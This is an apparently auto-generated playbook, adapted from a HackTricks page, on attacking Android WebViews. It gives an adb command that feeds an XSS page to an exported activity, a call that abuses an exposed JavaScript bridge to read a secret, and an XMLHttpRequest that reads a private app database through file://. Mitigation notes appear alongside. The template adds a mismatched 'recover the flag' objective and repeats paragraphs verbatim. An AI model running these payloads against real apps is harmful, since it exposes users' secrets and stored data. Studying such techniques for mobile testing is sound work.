# Webview Attacks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E0AE8EA758531BE`
> Repository: shishirsub10/hacktricks
> Original path: mobile-pentesting/android-app-pentesting/webview-attacks.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/android-app-pentesting/webview-attacks.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

A critical aspect of Android development involves the correct handling of WebViews. This guide highlights key configurations and security practices to mitigate risks associated with WebView usage.

## Concept

A critical aspect of Android development involves the correct handling of WebViews. This guide highlights key configurations and security practices to mitigate risks associated with WebView usage.

## Objective

Reproduce the documented solution for Webview Attacks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- loadUrl
- JavaScript and Intent Scheme Handling
- Implementing a JavaScript Bridge
- Implementing a JavaScript Bridge (command 2)

## Tools

file

## Phases

### analysis: loadUrl

This is a common function used to load arbitrary URLs in a webviwe: Ofc, a potential attacker should never be able to control the URL that an application is going to load.

```java
webview.loadUrl("")
```

### analysis: **JavaScript and Intent Scheme Handling**

JavaScript: Disabled by default in WebViews, it can be enabled via setJavaScriptEnabled(). Caution is advised as enabling JavaScript without proper safeguards can introduce security vulnerabilities. Intent Scheme: WebViews can handle the intent scheme, potentially leading to exploits if not carefully managed. An example vulnerability involved an exposed WebView parameter "support\_url" that could be exploited to execute cross-site scripting (XSS) attacks. Exploitation example using adb: {% code

```bash
adb.exe shell am start -n com.tmh.vulnwebview/.SupportWebView –es support_url "https://example.com/xss.html"
```

### analysis: Implementing a JavaScript Bridge

JavaScript interfaces can interact with native code, as shown in the examples where a class method is exposed to JavaScript: JavaScript Bridge is enabled by adding an interface to the WebView: Potential exploitation through JavaScript, for instance, via an XSS attack, enables the calling of exposed Java methods: To mitigate risks, restrict JavaScript bridge usage to code shipped with the APK and prevent loading JavaScript from remote sources. For older devices, set the minimum API level to 17.

```javascript
@JavascriptInterface
public String getSecret() {
    return "SuperSecretPassword";
};
```

### analysis: Implementing a JavaScript Bridge (command 2)

JavaScript interfaces can interact with native code, as shown in the examples where a class method is exposed to JavaScript: JavaScript Bridge is enabled by adding an interface to the WebView: Potential exploitation through JavaScript, for instance, via an XSS attack, enables the calling of exposed Java methods: To mitigate risks, restrict JavaScript bridge usage to code shipped with the APK and prevent loading JavaScript from remote sources. For older devices, set the minimum API level to 17.

```javascript
webView.addJavascriptInterface(new JavascriptBridge(), "javascriptBridge");
webView.reload();
```

### analysis: Implementing a JavaScript Bridge (command 3)

JavaScript interfaces can interact with native code, as shown in the examples where a class method is exposed to JavaScript: JavaScript Bridge is enabled by adding an interface to the WebView: Potential exploitation through JavaScript, for instance, via an XSS attack, enables the calling of exposed Java methods: To mitigate risks, restrict JavaScript bridge usage to code shipped with the APK and prevent loading JavaScript from remote sources. For older devices, set the minimum API level to 17.

Documented artifact:
alert(javascriptBridge.getSecret());

### analysis: Enabling Remote Debugging

Remote debugging can be enabled for all WebViews within an application by: To conditionally enable debugging based on the application's debuggable state:

```java
if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
    WebView.setWebContentsDebuggingEnabled(true);
}
```

**Expected:** if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
    if (0 != (getApplicationInfo().flags & ApplicationInfo.FLAG_DEBUGGABLE))
    { WebView.setWebContentsDebuggingEnabled(true); }
}

### exfiltration: Exfiltrate arbitrary files

Demonstrates the exfiltration of arbitrary files using an XMLHttpRequest:

```javascript
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
    if (xhr.readyState == XMLHttpRequest.DONE) {
        alert(xhr.responseText);
    }
}
xhr.open('GET', 'file:///data/data/com.authenticationfailure.wheresmybrowser/databases/super_secret.db', true);
xhr.send(null);
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `mobile-pentesting/android-app-pentesting/webview-attacks.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/mobile-pentesting/android-app-pentesting/webview-attacks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
